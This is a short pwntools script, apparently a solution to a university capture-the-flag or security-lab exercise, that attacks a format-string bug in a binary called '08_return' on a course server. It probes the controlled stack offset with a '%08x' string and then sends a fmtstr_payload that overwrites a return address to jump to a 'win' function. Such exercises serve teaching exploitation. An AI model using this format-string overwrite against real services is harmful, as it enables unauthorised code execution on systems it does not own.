from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23198

# Step 1 - Verify that the 7th register has 41414141 (we control the 7th register)
s = remote(SERVER, PORT, timeout=9999)
s.sendline(b"AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x")
response = s.recvline()
print(response)
s.close()

# Step 2 - Write to the 7th register (using the first address of the stack in return_address)
s = remote(SERVER, PORT, timeout=9999)
elf = ELF("08_return")
win_address = elf.symbols["win"]
return_address = 0xFFFFDC6C + 0x90

s.sendline(fmtstr_payload(7, {return_address: win_address}))
s.interactive()
